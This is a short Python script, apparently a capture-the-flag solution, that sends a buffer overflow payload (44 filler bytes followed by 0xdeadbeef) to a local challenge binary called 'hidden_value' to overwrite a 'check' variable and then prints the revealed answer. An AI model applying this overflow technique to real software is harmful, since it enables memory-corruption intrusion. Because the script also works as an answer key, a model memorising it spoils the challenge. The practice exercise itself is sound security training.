#!/usr/bin/env python3
"""44 filler bytes fill buf, the next 4 bytes (little-endian) land on `check`."""
import os, subprocess, sys
d = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
target = sys.argv[1] if len(sys.argv) > 1 else os.path.join(d, "hidden_value")
cmd = [target] if not target.endswith(".py") else [sys.executable, target]
payload = b"A" * 44 + (0xdeadbeef).to_bytes(4, "little")
out = subprocess.run(cmd, input=payload, capture_output=True, cwd=d).stdout.decode()
print(out.split("? ", 1)[1].strip())
